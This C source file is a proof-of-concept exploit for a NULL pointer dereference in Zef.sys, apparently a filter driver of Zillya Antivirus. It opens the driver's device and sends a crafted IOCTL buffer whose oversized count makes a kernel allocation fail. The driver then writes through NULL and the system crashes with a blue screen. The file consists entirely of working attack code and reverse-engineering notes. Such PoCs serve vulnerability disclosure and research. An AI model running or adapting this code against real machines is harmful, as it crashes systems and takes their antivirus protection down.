/*
 * zef_bsod.c — Zef.sys NULL Pointer Dereference PoC
 *
 * Target:  Zef.sys (Zillya Engine Filter, Zillya Antivirus 3.1.13.0)
 * Device:  \\.\EvFilterTest
 * IOCTL:   0x9C402414
 * Bug:     FUN_140002690 does not check ExAllocatePoolWithTag return value
 * Result:  BSOD (PAGE_FAULT_IN_NONPAGED_AREA)
 *
 * Compile: cl /W4 zef_bsod.c /Fe:zef_bsod.exe
 *
 * WARNING: This WILL crash the system. Use only in a VM.
 */

#include <windows.h>
#include <stdio.h>

#define IOCTL_SET_RULES_V2  0x9C402414

int main(void)
{
    HANDLE hDevice = CreateFileA(
        "\\\\.\\EvFilterTest",
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL);

    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Cannot open device \\\\.\\EvFilterTest (error %lu)\n",
               GetLastError());
        printf("[-] Is Zef.sys loaded? (fltmc load Zef)\n");
        return 1;
    }

    printf("[*] Device opened: \\\\.\\EvFilterTest\n");
    printf("[!] Sending IOCTL 0x9C402414 with count=0x10000000\n");
    printf("[!] This triggers a 4GB allocation that fails (returns NULL)\n");
    printf("[!] The driver writes through NULL -> BSOD\n\n");

    /*
     * Reversed input format for IOCTL 0x9C402414:
     *
     *   [0x00] uint32  header_value = 0
     *   [0x04] uint32  count = 0x10000000  (256M entries)
     *
     * The body deserializer (FUN_140002690) computes:
     *   array_size = count * 16 = 0x10000000 * 0x10 = 0x100000000 (4 GB)
     *   array = ExAllocatePoolWithTag(NonPagedPool, 4GB, 'Zill')
     *   -> returns NULL (allocation too large)
     *
     * Then WITHOUT checking for NULL:
     *   object->array = NULL
     *   object->count = 0x10000000
     *   for (i = 0; i < count; i++):
     *       array[i].Buffer = 0        <- writes to [NULL + 0x08]
     *       -> PAGE_FAULT_IN_NONPAGED_AREA -> BSOD
     */

    unsigned char buf[32];
    memset(buf, 0, sizeof(buf));

    /* Header (4 bytes) — parsed by header vtable, value doesn't matter */
    *(unsigned int *)(buf + 0) = 0;

    /* Body: count = 0x10000000 (256M entries x 16 bytes = 4GB) */
    *(unsigned int *)(buf + 4) = 0x10000000;

    /* Dummy entry (never reached — crash happens before parsing entries) */
    *(unsigned short *)(buf + 8)  = 4;          /* MaximumLength */
    *(unsigned short *)(buf + 10) = 4;          /* Length */
    *(unsigned int *)(buf + 12)   = 0x41414141; /* data */

    DWORD returned = 0;
    BOOL ok = DeviceIoControl(
        hDevice,
        IOCTL_SET_RULES_V2,
        buf, sizeof(buf),
        NULL, 0,
        &returned,
        NULL);

    /* If execution reaches here, the system did NOT crash */
    printf("[?] DeviceIoControl returned: %s (error %lu)\n",
           ok ? "SUCCESS" : "FAILED", GetLastError());
    printf("[?] No BSOD — driver may validate allocation result on this version\n");

    CloseHandle(hDevice);
    return 0;
}
